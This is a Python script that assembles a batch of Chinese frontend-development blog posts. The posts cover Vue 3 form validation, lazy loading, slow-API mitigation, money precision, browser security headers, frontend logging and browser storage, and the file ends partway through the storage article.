# -*- coding: utf-8 -*-
"""第十二批：补齐 2026 年各月的第二篇（每月至少 2 篇）。"""
import json
import os
import re

清单 = []


def 加(标题, 分类, 日期, 块, 标签=None):
    清单.append(
        {
            "标题": 标题,
            "分类": 分类,
            "日期": 日期,
            "标签": 标签 or [],
            "摘要": "",
            "正文": 块.strip("\n") + "\n",
        }
    )


加(
    "Vue3 的表单校验：我最后没用校验库",
    "vue3",
    "2026-01-20",
    r"""
收货地址表单有六个字段，校验规则加起来十几条。试了 VeeValidate 和 vee-validate，最后手写了。

## 先看需求

```ts
interface 地址 {
  收货人: string      // 必填，2-20 字
  手机号: string      // 必填，1[3-9]开头11位
  省: string          // 必填
  市: string          // 必填
  详细地址: string    // 必填，5-100 字
  邮编: string        // 选填，6 位数字
}
```

六条必填、两条长度、一条正则、一条选填格式。

## 校验库的方案

```vue
<script setup>
import { useForm } from 'vee-validate'
import * as yup from 'yup'

const 规则 = yup.object({
  收货人: yup.string().required('请填收货人').min(2).max(20),
  手机号: yup.string().required('请填手机号').matches(/^1[3-9]\d{9}$/, '手机号格式不对'),
  省: yup.string().required('请选择省份'),
  市: yup.string().required('请选择城市'),
  详细地址: yup.string().required('请填详细地址').min(5).max(100),
  邮编: yup.string().matches(/^\d{6}$/, '邮编是 6 位数字').nullable(),
})

const { handleSubmit, errors } = useForm({ validationSchema: 规则 })
</script>
```

能跑。但装了 `vee-validate`（约 30KB）+ `yup`（约 60KB），为了十条规则。

## 手写的方案

```ts
// 校验.ts
type 结果 = string | null

export function 校验地址(地址: 地址): Record<string, string> {
  const 错: Record<string, string> = {}

  const 收货人 = 地址.收货人.trim()
  if (!收货人) 错.收货人 = '请填收货人'
  else if (收货人.length < 2) 错.收货人 = '至少 2 个字'
  else if (收货人.length > 20) 错.收货人 = '最多 20 个字'

  const 手机 = 地址.手机号.trim()
  if (!手机) 错.手机号 = '请填手机号'
  else if (!/^1[3-9]\d{9}$/.test(手机)) 错.手机号 = '手机号格式不对'

  if (!地址.省) 错.省 = '请选择省份'
  if (!地址.市) 错.市 = '请选择城市'

  const 详细 = 地址.详细地址.trim()
  if (!详细) 错.详细地址 = '请填详细地址'
  else if (详细.length < 5) 错.详细地址 = '至少 5 个字'
  else if (详细.length > 100) 错.详细地址 = '最多 100 个字'

  const 邮编 = 地址.邮编.trim()
  if (邮编 && !/^\d{6}$/.test(邮编)) 错.邮编 = '邮编是 6 位数字'

  return 错
}
```

四十行，零依赖，能被单元测试。

## 组件里用

```vue
<script setup lang="ts">
import { ref, computed } from 'vue'
import { 校验地址 } from './校验'

const 地址 = ref<地址>({ 收货人: '', 手机号: '', 省: '', 市: '', 详细地址: '', 邮编: '' })
const 碰过 = ref<Record<string, boolean>>({})

const 错误们 = computed(() => 校验地址(地址.value))

// 只在「碰过这个字段」之后才显示错误 —— 一打开就满屏红字不友好
function 该显示(字段: string): string | null {
  return 碰过.value[字段] ? 错误们.value[字段] : null
}

function 记碰过(字段: string) {
  碰过.value[字段] = true
}

const 能提交 = computed(() => Object.keys(错误们.value).length === 0)
</script>

<template>
  <form @submit.prevent="提交">
    <label>
      收货人
      <input v-model="地址.收货人" @blur="记碰过('收货人')">
      <span v-if="该显示('收货人')" class="错误">{{ 该显示('收货人') }}</span>
    </label>
    <!-- ... -->
    <button :disabled="!能提交">保存</button>
  </form>
</template>
```

## 「只碰过才提示」这个细节

不写的话，用户刚打开表单，六个字段全红。体验很差。

```ts
const 碰过 = ref({})
```

每个字段 `@blur` 时标记一下，之后才显示这个字段的错误。

提交时全部标记：

```ts
async function 提交() {
  // 点提交就把所有字段都标成「碰过」
  for (const 键 of Object.keys(地址.value)) {
    碰过.value[键] = true
  }
  if (!能提交.value) return
  await 接口.保存地址(地址.value)
}
```

## 什么时候还是该用库

三种情况：

**一、动态表单**

字段数量、类型在运行时才确定，手写校验要处理各种组合。

**二、复杂联动**

「选了 A 才显示 B，B 必填」这类，用库的 schema 描述比手写清晰。

**三、多语言**

库自带错误消息的 i18n 支持。

## 一个实际的对比

| | 手写 | vee-validate + yup |
|---|---|---|
| 代码量 | 40 行 | 30 行配置 + 60KB 依赖 |
| 学习成本 | 无 | 两个库的 API |
| 灵活性 | 完全自由 | 受 schema 表达力限制 |
| 测试 | 直接测函数 | 要挂载组件 |
| 首屏体积 | 0 | +90KB |

六字段的表单，手写更划算。字段超过二十个、或者要动态生成，就该上库。

## 后端也要校验

前端校验只是**体验**，不是**安全**。

```python
from rest_framework import serializers

class 地址序列化(serializers.Serializer):
    收货人 = serializers.CharField(min_length=2, max_length=20)
    手机号 = serializers.RegexField(r'^1[3-9]\d{9}$')
    省 = serializers.CharField(max_length=20)
    市 = serializers.CharField(max_length=20)
    详细地址 = serializers.CharField(min_length=5, max_length=100)
    邮编 = serializers.RegexField(r'^\d{6}$', required=False, allow_blank=True)
```

前端校验给用户即时反馈，后端校验防绕过（有人直接发请求）。

**两边的规则要一致** —— 不一致的话，前端说可以提交，后端拒绝，用户会懵。

规则写在注释里对齐：

```ts
// 和后端 地址序列化 保持一致
```

## 一个反思

一开始用了校验库，因为「专业项目都该用库」。

改手写的原因：这份表单的规则是固定的、字段是固定的、也不多语言。库带来的灵活性完全用不上，只是多了 90KB 和一个要学的新 API。

判断标准不是「有没有库」，是**这份需求值不值得引入依赖**。
""",
    标签=["Vue3", "表单", "校验"],
)

加(
    "图片懒加载的三种实现，以及为什么我选了最简单的",
    "前端工程化",
    "2026-02-18",
    r"""
商品列表一屏二十张图，滚动加载。三种做法。

## 方案一：IntersectionObserver

```vue
<script setup>
import { ref, onMounted, onUnmounted } from 'vue'

const 图们 = ref<HTMLElement[]>([])
let 观察: IntersectionObserver | null = null

onMounted(() => {
  观察 = new IntersectionObserver((条们) => {
    条们.forEach((条) => {
      if (!条.isIntersecting) return
      const 图 = 条.target as HTMLImageElement
      图.src = 图.dataset.src || ''
      观察?.unobserve(图)
    })
  }, { rootMargin: '200px' })

  图们.value.forEach((图) => 观察?.observe(图))
})

onUnmounted(() => 观察?.disconnect())
</script>

<template>
  <img v-for="项 in 商品们" :key="项.id" :data-src="项.图片" ref="图们" alt="">
</template>
```

`rootMargin: '200px'` 表示「提前 200px 就开始加载」，用户滚到之前图已经好了。

## 方案二：原生 loading="lazy"

```html
<img :src="项.图片" loading="lazy" width="240" height="180" alt="">
```

一行。浏览器自己判断什么时候加载。

## 方案三：分页 + 只渲染可见

```vue
<script setup>
import { useVirtualList } from '@vueuse/core'

const { list, containerProps, wrapperProps } = useVirtualList(商品们, { itemHeight: 200 })
</script>

<template>
  <div v-bind="containerProps" style="height: 800px; overflow: auto">
    <div v-bind="wrapperProps">
      <div v-for="项 in list" :key="项.data.id" style="height: 200px">
        {{ 项.data.名字 }}
      </div>
    </div>
  </div>
</template>
```

只渲染视口内的，一万条也不卡。但要固定行高，而且滚动条位置要自己算。

## 我选了方案二

理由：

1. **一行代码**，不用管生命周期、不用 `unobserve`、不用清理
2. **浏览器原生**，Chrome 76+、Safari 16+ 都支持，覆盖够
3. 商品列表每页 20 条，不是一万条

## 但方案二有个前提

**必须写 width 和 height。**

```html
<!-- 不写：加载前高度是 0，布局跳动 -->
<img :src="项.图片" loading="lazy">

<!-- 写了：预留空间，不跳 -->
<img :src="项.图片" loading="lazy" width="240" height="180">
```

不写尺寸的话，图片加载完成会把下面的内容往下推，用户看着页面在抖。这叫 CLS（布局偏移），Lighthouse 会扣分。

## 什么时候方案二不够

### 一、需要「加载中」的占位

```html
<img :src="项.图片" loading="lazy" @load="项.已加载 = true">
<div v-if="!项.已加载" class="骨架"></div>
```

原生 `loading="lazy"` 不提供「正在加载」事件（`load` 在完成时才有）。要做骨架图还是得用 IntersectionObserver。

### 二、要支持很老的浏览器

```js
// 检测支持度
const 支持懒加载 = 'loading' in HTMLImageElement.prototype
```

不支持时降级到 IntersectionObserver。

### 三、列表上万条

DOM 节点本身就撑不住。这时候要虚拟列表（方案三），或者分页。

## 实际的效果

| | 首屏图片请求 | 首屏时间 | 流量（20 张） |
|---|---|---|---|
| 不懒加载 | 20 个 | 2.1s | 10MB |
| 原生 lazy | 3 个 | 0.5s | 1.5MB |
| IntersectionObserver | 3 个 | 0.5s | 1.5MB |

前两种效果一样，后者多了几十行代码。

## 一个坑：Safari 的 lazy 行为

Safari 16 之前对 `loading="lazy"` 的支持有差异 —— 它在某些情况下会加载比视口多很多的图片。测试时要在真机上看 Network 面板，别只看 Chrome。

## 另一个坑：轮播 / 横向滚动

```html
<div class="横向滚动">
  <img v-for="项 in 图们" loading="lazy">
</div>
```

横向滚动时，浏览器的懒加载判断可能不准确（它主要按垂直方向算）。实际表现是「滑到才加载」，有闪烁。

这种情况用 IntersectionObserver 指定 `root` 为滚动容器更稳。

## 后端也要配合

```python
# 生成多尺寸
def 生成缩略图(原图路径, 宽):
    ...

# 接口返回多个地址
return {
    '图片': '/上传/原图.jpg',
    '缩略图': '/上传/原图-480.jpg',
    '小图': '/上传/原图-240.jpg',
}
```

前端按场景选：

```html
<!-- 列表用缩略图 -->
<img :src="项.缩略图" loading="lazy" width="240" height="180">

<!-- 详情页用原图 -->
<img :src="项.图片">
```

只做懒加载不做尺寸优化，总量还是大。**两者要一起做。**

## 一个判断顺序

```
1. 先把图片压小（这是最大收益，不是懒加载）
2. 再写 width/height（防布局跳动）
3. 再加 loading="lazy"（省流量、加快首屏）
4. 真的上万条才考虑虚拟列表
```

反过来（先上虚拟列表）投入大、收益小。
""",
    标签=["图片", "性能", "前端"],
)

加(
    "接口返回太慢，前端能做什么",
    "接口联调",
    "2026-03-20",
    r"""
后端接口 1.5 秒，暂时优化不了。前端有三件事能做。

## 一、先让页面有东西

骨架屏：

```vue
<template>
  <div v-if="加载中" class="骨架">
    <div v-for="i in 6" :key="i" class="骨架卡">
      <div class="骨架图"></div>
      <div class="骨架行"></div>
      <div class="骨架行 短"></div>
    </div>
  </div>
  <商品墙 v-else :商品们="商品们" />
</template>
```

```css
.骨架卡 {
  background: linear-gradient(100deg, #f0ece2 30%, #f8f5ef 50%, #f0ece2 70%);
  background-size: 200% 100%;
  animation: 扫光 1.4s infinite;
}

@keyframes 扫光 {
  from { background-position: 100% 0; }
  to { background-position: -100% 0; }
}
```

用户在大约 200ms 内看到「有内容在加载」，就不会觉得页面卡死。

**体感上，有骨架屏的 1.5 秒比白屏 0.8 秒更「快」。**

## 二、能并行的都并行

```ts
// 串行：1.5 + 0.8 = 2.3 秒
const 商品们 = await 接口.取商品们()
const 分类们 = await 接口.取分类()

// 并行：max(1.5, 0.8) = 1.5 秒
const [商品们, 分类们] = await Promise.all([
  接口.取商品们(),
  接口.取分类(),
])
```

## 三、分片加载

首屏只要 8 条，剩下的滚到底再拿：

```vue
<script setup>
const 商品们 = ref<商品[]>([])
const 页 = ref(1)

async function 加载第一屏() {
  const 数据 = await 接口.取商品们({ 页: 1, 每页: 8 })
  商品们.value = 数据.列表
}

const 观察底 = new IntersectionObserver(async (条们) => {
  if (!条们[0].isIntersecting) return
  页.value += 1
  const 数据 = await 接口.取商品们({ 页: 页.value, 每页: 8 })
  商品们.value.push(...数据.列表)
}, { rootMargin: '300px' })
</script>
```

用户看到第一屏的时间从 1.5 秒变成「后端返回 8 条的时间」（假设 400ms）。

## 四、预取下一页

用户可能往下翻，提前拿好：

```ts
// 第一屏加载完，空闲时预取第二页
requestIdleCallback(() => {
  接口.取商品们({ 页: 2, 每页: 8 }).then(数据 => {
    预取缓存.set(2, 数据)
  })
})
```

滚到底时直接用缓存，用户感觉「秒开」。

要控制预取范围 —— 预取太多反而抢带宽。

## 五、把慢的一部分拆出去

接口返回里有两部分：商品基本信息（快）和评论统计（慢）。

```json
{
  "列表": [{ "id": 1, "名字": "牛奶", "价格": 10 }],
  "评论统计": { "1": 23, "2": 5 }
}
```

拆成两个接口：

```ts
// 先拿主体
const 数据 = await 接口.取商品们()
商品们.value = 数据.列表      // 400ms 就显示了

// 评论统计后到
接口.取评论统计(商品们.value.map(项 => 项.id)).then(统计 => {
  合并统计(统计)
})
```

页面骨架 400ms 就能铺好，数字再慢慢填。

## 六、本地缓存

```ts
const 缓存键 = '商品列表'
const 缓存时长 = 60 * 1000

function 读缓存() {
  try {
    const 存着 = JSON.parse(localStorage.getItem(缓存键) || 'null')
    if (!存着) return null
    if (Date.now() - 存着.时间 > 缓存时长) return null
    return 存着.数据
  } catch {
    return null
  }
}

async function 取商品们() {
  const 缓存 = 读缓存()
  if (缓存) {
    // 先用缓存渲染，同时后台刷新
    商品们.value = 缓存
    接口.取商品们().then(数据 => {
      商品们.value = 数据.列表
      localStorage.setItem(缓存键, JSON.stringify({ 时间: Date.now(), 数据: 数据.列表 }))
    })
    return
  }

  商品们.value = (await 接口.取商品们()).列表
}
```

用户第二次打开是「瞬间有内容」，然后静默更新。

这就是 SWR（stale-while-revalidate）的思路。

## 七、别做的三件事

### 一、别用假的加载进度条

```ts
// 不要：假装在加载
let 进度 = 0
setInterval(() => 进度 = Math.min(95, 进度 + 7), 200)
```

用户不傻。真慢就是慢，进度条跑到 95% 卡住更难受。

### 二、别把接口调到不分页

```ts
// 不要：一次拿全部
const 全部 = await 接口.取商品们({ 每页: 10000 })
```

接口更慢了，前端也会卡。

### 三、别用 `setTimeout` 假装优化

```ts
// 不要
await new Promise(r => setTimeout(r, 500))
```

只是让用户多等 500ms。

## 一个组合的效果

| 做法 | 首屏可见 | 数据完整 |
|---|---|---|
| 原始 | 1.5s | 1.5s |
| 加骨架屏 | 0.2s | 1.5s |
| 加并行 | 0.2s | 1.5s（但少了 0.8s 的第二次等待） |
| 加分片 | 0.2s | 0.4s（第一屏） |
| 加预取 | 0.2s | 0.1s（第二屏） |
| 加缓存 | 0s | 0.1s（静默刷新） |

前端的优化空间在于**「用户什么时候看到有用的东西」**，不是「接口多快」。

## 一个边界

如果接口慢到 5 秒以上，前端做什么都救不了。骨架屏放 5 秒用户也会走。

这时候要么后端优化（加索引、改异步），要么在前端明确提示「正在处理，稍等」，而不是假装很快。
""",
    标签=["性能", "接口", "前端"],
)

加(
    "前端处理大数字和金额的几个坑",
    "javascript",
    "2026-04-20",
    r"""
金额、数量、时间戳，这三个东西精度和格式都容易出错。

## 一、浮点数不能直接比

```js
0.1 + 0.2 === 0.3        // false
0.1 + 0.2                // 0.30000000000000004
```

判等会失败，累加会偏差。

## 二、金额用整数（分）

```ts
// 类型约定：所有金额字段都是「分」
interface 商品 {
  id: number
  名字: string
  价格分: number       // 1990 表示 19.90 元
}

// 计算
const 合计分 = 商品们.reduce((和, 项) => 和 + 项.价格分 * 项.数量, 0)

// 显示
function 元(分: number): string {
  return (分 / 100).toFixed(2)
}

元(1990)      // '19.90'
```

全程整数，不会出现精度问题。

## 三、后端也要传分

```python
# 错：传浮点
return {'价格': float(商品.价格)}

# 对：传分
return {'价格分': int(商品.价格 * 100)}
```

`Decimal * 100` 再转 `int` 是精确的。`float` 转过去可能变成 `1990.0000000001`。

## 四、四舍五入要看清用的是哪种

```js
(1.005).toFixed(2)      // '1.00'   不是 '1.01'
```

`toFixed` 用的是「银行家舍入」的变体，而且受浮点表示影响。

正确的四舍五入：

```ts
function 保留两位(值: number): string {
  // 先转成整数运算，避开浮点
  return (Math.round(值 * 100) / 100).toFixed(2)
}
```

金额用整数分就不存在这个问题。

## 五、大整数会丢精度

```js
const 编号 = 1234567890123456789
console.log(编号)       // 1234567890123456800  ← 后几位变了
```

JS 的 `Number` 是双精度浮点，安全整数范围是 ±2^53-1（约 9e15）。订单号、用户 ID 超过就会错。

三种处理：

### 一、后端传字符串

```python
return {'订单号': str(订单.订单号)}
```

### 二、用 BigInt

```js
const 编号 = 1234567890123456789n
typeof 编号        // 'bigint'
```

但 BigInt 不能和 Number 混算，`JSON.stringify` 也不支持。

### 三、用库

```ts
import BigNumber from 'bignumber.js'
```

对订单号这种「只是标识，不参与计算」的，传字符串最省事。

## 六、数字格式化

```ts
// 千分位
(1234567.89).toLocaleString('zh-CN')      // '1,234,567.89'

// 指定小数位
(1234.5).toLocaleString('zh-CN', { minimumFractionDigits: 2 })   // '1,234.50'

// 紧凑（1.2万）
new Intl.NumberFormat('zh-CN', { notation: 'compact' }).format(12345)   // '1.2万'

// 百分比
new Intl.NumberFormat('zh-CN', { style: 'percent' }).format(0.123)      // '12%'
```

`Intl.NumberFormat` 是原生的，别自己写正则。

## 七、输入框的数字

```html
<input type="number" v-model.number="数量">
```

`v-model.number` 会把字符串转成数字。但用户清空时得到 `''`，`Number('')` 是 `0`。

```ts
// 更稳
const 数量 = computed({
  get: () => 原始数量.value,
  set: (值) => {
    const 数 = Number(值)
    原始数量.value = Number.isFinite(数) && 数 > 0 ? Math.floor(数) : 1
  },
})
```

清空、输负数、输小数都兜住。

## 八、数量上限和下限

```ts
const 最大 = Math.min(99, 商品.库存)
const 数量 = Math.max(1, Math.min(用户输入, 最大))
```

不夹住的话，用户能输入 9999 件，提交时后端报错。

## 九、时间戳的单位

```
1729000000       秒（后端常见）
1729000000000    毫秒（JS 的 Date.now()）
```

```js
new Date(1729000000)       // 1970-01-20 —— 当毫秒解析了
new Date(1729000000000)    // 2024-10-15 —— 对
```

后端返回秒的话要乘 1000：

```ts
const 时间 = new Date(秒 * 1000)
```

**接口文档一定要写清单位。**

## 十、一个完整的工具模块

```ts
// 金额.ts
export const 元转分 = (元: number | string): number =>
  Math.round(Number(元) * 100)

export const 分转元 = (分: number): string => (分 / 100).toFixed(2)

export const 显示金额 = (分: number): string =>
  '¥' + (分 / 100).toLocaleString('zh-CN', {
    minimumFractionDigits: 2,
    maximumFractionDigits: 2,
  })

export const 是一笔金额 = (值: unknown): 值 is number =>
  typeof 值 === 'number' && Number.isInteger(值) && 值 >= 0
```

`是一笔金额` 用来在接口返回后校验 —— 如果后端不小心传了浮点，能提前发现。

## 一个真实的 bug

```ts
// 优惠券「满 100 减 10」
const 能达到 = 合计 >= 100
```

`合计` 是 `99.99 + 0.01 = 100.00000000000001`，判定能减，但实际应该整除 100.00。

改成整数分：

```ts
const 能达到 = 合计分 >= 10000
```

`9999 + 1 = 10000`，精确。

**金额相关的计算，全程整数。** 这条能避开九成的坑。
""",
    标签=["金额", "数字", "精度"],
)

加(
    "跨域之外：前端还能被哪些策略拦住",
    "接口联调",
    "2026-05-20",
    r"""
除了 CORS，还有几种安全策略会让请求或资源加载失败。

## 一、CORS（最常见）

```
Access to fetch at 'https://api.商店.com/商品/' from origin 'https://商店.com'
has been blocked by CORS policy
```

已经写过。要点：响应头要有 `Access-Control-Allow-Origin`，带 cookie 时不能是 `*`。

## 二、CSP（内容安全策略）

```
Refused to load the script 'https://cdn.example.com/x.js'
because it violates the following Content Security Policy directive:
"script-src 'self'"
```

服务器通过响应头声明「允许从哪加载什么」：

```
Content-Security-Policy: default-src 'self'; script-src 'self' https://cdn.example.com
```

限制很细：

| 指令 | 管什么 |
|---|---|
| `default-src` | 兜底，其他没写的都按这个 |
| `script-src` | JS |
| `style-src` | CSS |
| `img-src` | 图片 |
| `connect-src` | fetch / XHR / WebSocket |
| `font-src` | 字体 |
| `frame-src` | iframe |

## 三、X-Frame-Options

```
Refused to display 'https://商店.com/结算' in a frame because it set
'X-Frame-Options' to 'deny'.
```

禁止别的站用 iframe 嵌你的页面。防点击劫持。

```nginx
add_header X-Frame-Options "DENY" always;
# 或者允许同源嵌套
add_header X-Frame-Options "SAMEORIGIN" always;
```

## 四、混合内容（Mixed Content）

```
Mixed Content: The page at 'https://商店.com' was loaded over HTTPS,
but requested an insecure image 'http://cdn.com/x.png'.
This request has been blocked.
```

HTTPS 页面里加载 HTTP 资源。浏览器默认拦截（对于脚本、样式），图片可能降级但会警告。

修法：

```html
<!-- 不要写死协议 -->
<img src="http://cdn.com/x.png">

<!-- 用协议相对（继承页面协议） -->
<img src="//cdn.com/x.png">

<!-- 或者直接 HTTPS -->
<img src="https://cdn.com/x.png">
```

Nginx 加个升级头：

```nginx
add_header Content-Security-Policy "upgrade-insecure-requests" always;
```

## 五、CORP（Cross-Origin Resource Policy）

```
net::ERR_BLOCKED_BY_RESPONSE.NotSameOrigin
```

资源被声明「只给同源用」：

```
Cross-Origin-Resource-Policy: same-origin
```

三种值：

- `same-origin` —— 只有同源能加载
- `same-site` —— 同站（子域名之间的算同站）
- `cross-origin` —— 谁都能加载

CDN 上的图片如果设成 `same-origin`，别的站引用就会失败。

## 六、COEP（Cross-Origin-Embedder-Policy）

```
net::ERR_BLOCKED_BY_RESPONSE.NotSameOriginAfterDefaultedToSameOriginByCoep
```

页面声明「我加载的所有资源都必须明确允许跨源」：

```
Cross-Origin-Embedder-Policy: require-corp
```

用了它之后，所有跨源资源必须带 `Cross-Origin-Resource-Policy: cross-origin` 或者通过 CORS 拿。

**为什么用 COEP**：它是启用 `SharedArrayBuffer` 和精确计时器（`performance.now()` 高精度）的前提。做视频处理、在线协作才需要。

## 七、COOP（Cross-Origin-Opener-Policy）

```
Cross-Origin-Opener-Policy: same-origin
```

隔离浏览上下文，防止别的窗口通过 `window.opener` 操作你的页面。

## 八、SRI（子资源完整性）

```
Failed to find a valid digest in the 'integrity' attribute for resource
'https://cdn.com/x.js' with computed SHA-256 integrity '...'.
The resource has been blocked.
```

```html
<script src="https://cdn.com/vue.js"
        integrity="sha384-xxxxx"
        crossorigin="anonymous"></script>
```

校验 CDN 上的文件有没有被篡改。文件内容变了 hash 对不上就拒绝加载。

**CDN 挂了或者被投毒时，SRI 能挡住。**

## 九、Private Network Access

```
Access to fetch at 'http://192.168.1.10/api' from origin 'https://商店.com'
has been blocked by Private Network Access.
```

公网页面请求内网地址（`192.168.x.x`、`10.x.x.x`、`127.0.0.1`）。新版本 Chrome 会拦。

## 十、被拦时怎么判断是谁拦的

DevTools → Console 里的错误消息会指明策略：

| 消息里出现 | 谁的策略 |
|---|---|
| `CORS policy` | 跨域 |
| `Content Security Policy` | CSP |
| `X-Frame-Options` | 禁止 iframe |
| `Mixed Content` | HTTPS/HTTP 混用 |
| `Cross-Origin-Resource-Policy` | CORP |
| `integrity` | SRI |

Network 面板里请求状态可能是 `(blocked:origin)` 或 `(failed)`。

## 一个排查顺序

```
1. Console 看错误消息 → 认出是哪条策略
2. Network 看请求发出去没有
   · 没发出去 → 被策略拦在发送前（CORS 预检、CSP）
   · 发了但没响应 → 服务器或网络问题
3. 用 curl 试同一个地址 → 排除浏览器策略（curl 不受 CORS/CSP 限制）
```

第 3 步很关键 —— `curl` 能通说明服务器没问题，是浏览器策略。

## 一个实践建议

上线前用这些工具自查：

```bash
# 安全头检查
curl -I https://商店.com/ | grep -iE 'content-security|x-frame|x-content-type|strict-transport'

# 在线检查
# securityheaders.com
# observatory.mozilla.org
```

## 一个容易忽略的点

**CSP 配错了会让网站自己挂掉。**

```
Content-Security-Policy: default-src 'self'
```

这一条会把内联的 `<script>` 全禁掉（包括 Vue 的运行时、事件处理）。页面打开一片空白，Console 里一堆 CSP 报错。

上线前先用 `Content-Security-Policy-Report-Only` 试：

```
Content-Security-Policy-Report-Only: default-src 'self'
```

只报告不拦截，观察几天没问题再改成强制。
""",
    标签=["CSP", "安全", "策略"],
)

加(
    "前端日志：出问题时能不能查到原因",
    "前端工程化",
    "2026-06-20",
    r"""
用户说「点了没反应」。你的 Console 里什么都没有，因为那是他的浏览器。

## 前端也要有日志

```ts
// 日志.ts
type 级别 = 'info' | 'warn' | 'error'

interface 日志项 {
  级别: 级别
  消息: string
  详情?: unknown
  地址: string
  时间: string
  用户标识?: string
}

const 队列: 日志项[] = []
const 上限 = 50

export function 记(级别: 级别, 消息: string, 详情?: unknown) {
  const 项: 日志项 = {
    级别,
    消息,
    详情,
    地址: location.pathname + location.search,
    时间: new Date().toISOString(),
    用户标识: 取用户标识(),
  }

  队列.push(项)
  if (队列.length > 上限) 队列.shift()

  // 开发时直接打
  if (import.meta.env.DEV) {
    console[级别 === 'error' ? 'error' : 'log'](`[${级别}] ${消息}`, 详情 ?? '')
  }

  // 错误立即上报，info/warn 攒一批再发
  if (级别 === 'error') 上报([项])
}

let 待发: 日志项[] = []
let 定时: number | null = null

function 入队上报(项: 日志项) {
  待发.push(项)
  if (定时) return
  定时 = window.setTimeout(() => {
    上报(待发)
    待发 = []
    定时 = null
  }, 5000)
}

async function 上报(项们: 日志项[]) {
  if (!项们.length) return
  try {
    await fetch('/接口/前端日志/', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ 日志: 项们 }),
      keepalive: true,      // 页面关闭时也能发出去
    })
  } catch {
    // 上报失败就算了，不能再抛
  }
}
```

## 接住未捕获的错误

```ts
// 未捕获的异常
window.addEventListener('error', (事) => {
  记('error', '未捕获异常', {
    消息: 事.message,
    文件: 事.filename,
    行: 事.lineno,
    列: 事.colno,
    栈: 事.error?.stack,
  })
})

// 未处理的 Promise 拒绝
window.addEventListener('unhandledrejection', (事) => {
  记('error', '未处理的 Promise 拒绝', {
    原因: String(事.reason),
    栈: (事.reason as Error)?.stack,
  })
})
```

## 请求失败也要记

```ts
async function 请求<T>(路径: string, 选项: RequestInit = {}): Promise<T> {
  const 起 = performance.now()
  try {
    const 回 = await fetch(`${基地址}${路径}`, 选项)
    const 耗时 = Math.round(performance.now() - 起)

    if (!回.ok) {
      记('warn', '请求失败', { 路径, 状态: 回.status, 耗时 })
      throw new Error(`HTTP ${回.status}`)
    }

    if (耗时 > 2000) {
      记('warn', '慢请求', { 路径, 耗时 })
    }

    return 回.json()
  } catch (错) {
    记('error', '请求异常', { 路径, 错: String(错) })
    throw 错
  }
}
```

## 点击「没反应」也能查

```ts
// 关键操作打点
function 点加购(商品: 商品) {
  记('info', '点击加购', { 商品编号: 商品.id, 价格: 商品.价格 })
  try {
    接口.加购物车(商品.id, 1)
  } catch (错) {
    记('error', '加购失败', { 商品编号: 商品.id, 错: String(错) })
  }
}
```

用户说「点了没反应」，查日志：

- **有点击、没失败** → 请求成功了，是界面没更新（渲染问题）
- **有点击、有失败** → 接口报错了，看状态码
- **没点击记录** → 按钮根本没触发（事件没绑上，或者被遮挡）

这三种情况排查方向完全不同。**没有日志只能猜。**

## `keepalive` 的用处

```ts
fetch('/接口/前端日志/', { keepalive: true, ... })
```

用户关闭页面时，普通的 fetch 会被取消。`keepalive` 让请求在页面卸载后继续完成。

限制：请求体最大 64KB。

## 采样：不是所有日志都上报

```ts
// 只上报 10% 的正常日志，错误全报
const 采样率 = 0.1

function 该上报(级别: 级别): boolean {
  if (级别 === 'error') return true
  return Math.random() < 采样率
}
```

日志量大的时候，全量上报会压垮后端和带宽。

## 后端接口

```python
# 限流 + 简单存储
@限流('前端日志', 上限=20, 窗口秒=60)
def 收前端日志(请求):
    数据 = json.loads(请求.body)
    for 项 in 数据.get('日志', [])[:50]:      # 一次最多 50 条
        前端日志.objects.create(
            级别=项.get('级别', 'info')[:10],
            消息=(项.get('消息') or '')[:500],
            详情=项.get('详情'),
            地址=(项.get('地址') or '')[:500],
            用户标识=(项.get('用户标识') or '')[:100],
            ip=请求.META.get('HTTP_X_REAL_IP'),
            用户代理=(请求.META.get('HTTP_USER_AGENT') or '')[:300],
        )
    return JsonResponse({'成功': True})
```

**一定要限流** —— 不然有人恶意刷，数据库会被灌爆。

## 隐私

别记这些东西：

```ts
记('info', '输入手机号', { 手机号: '13800138000' })      // 不记
记('info', '提交表单', { 密码: '...' })                   // 不记
```

要记就脱敏：

```ts
function 打码(值: string): string {
  if (值.length <= 4) return '***'
  return 值.slice(0, 3) + '***' + 值.slice(-2)
}
```

## 第三方方案

- **Sentry** —— 最常用，有栈聚合、按版本分组、Source Map 支持
- **自建** —— 上面这套够用，但没 Source Map 解析（线上代码是压缩过的，栈看起来很难读）

Source Map 的问题：压缩后的栈是 `a.b.c at x.js:1:23456`，看不出是哪一行。Sentry 会拿 Source Map 还原。

自己搭的话，可以在构建时生成 Source Map 上传到服务器，报错时后端做映射。但工作量大。

## 一个务实的判断

- 个人项目、流量小 → 自己实现，一百行够
- 有真实用户、需要排查线上问题 → 上 Sentry（免费额度够小项目）
- 涉及支付、敏感操作 → 必须有，而且要审计留痕
""",
    标签=["日志", "排查", "前端"],
)

加(
    "浏览器存储：localStorage、sessionStorage、IndexedDB 怎么选",
    "javascript",
    "2026-07-20",
    r"""
三种存储，容量、生命周期、API 都不同。

## 对照表

| | localStorage | sessionStorage | IndexedDB | Cookie |
|---|---|---|---|---|
| 容量 | 5-10MB | 5-10MB | 几百 MB 到 GB | 4KB |
| 生命周期 | 永久 | 关闭标签页 | 永久 | 可设 |
| 同步/异步 | 同步 | 同步 | 异步 | 同步 |
| 存对象 | 只能字符串 | 只能字符串 | 任意结构 | 只能字符串 |
| 发到服务器 | 不会 | 不会 | 不会 | **每次请求都带** |
| 跨标签页 | 共享 | 不共享 | 共享 | 共享 |

## localStorage

```ts
// 存（只能字符串）
localStorage.setItem('主题', '暗')

// 取
const 主题 = localStorage.getItem('主题')      // '暗' 或 null

// 存对象要序列化
localStorage.setItem('筛选', JSON.stringify({ 分类: '生鲜', 页: 1 }))

// 取对象
const 筛选 = JSON.parse(localStorage.getItem('筛选') || '{}')

// 删
localStorage.removeItem('主题')

// 清空（慎用，同源的全部没了）
localStorage.clear()
```

**同步 API** —— 存大对象会阻塞主线程。

```ts
// 50KB 的数据，存一次约 1ms
// 5MB 的数据，可能要 100ms —— 期间页面卡住
```

## sessionStorage

API 和 localStorage 一样，区别是生命周期：

```ts
sessionStorage.setItem('下单草稿', JSON.stringify(表单))
```

关闭标签页就没了。适合「填到一半切走再回来」的草稿。

**注意**：`sessionStorage` 是**按标签页**隔离的。新开一个标签页访问同一个站，sessionStorage 是空的。

## IndexedDB

存大量结构化数据。API 是异步的、基于事件的，直接写很啰嗦。

```ts
// 原生写法
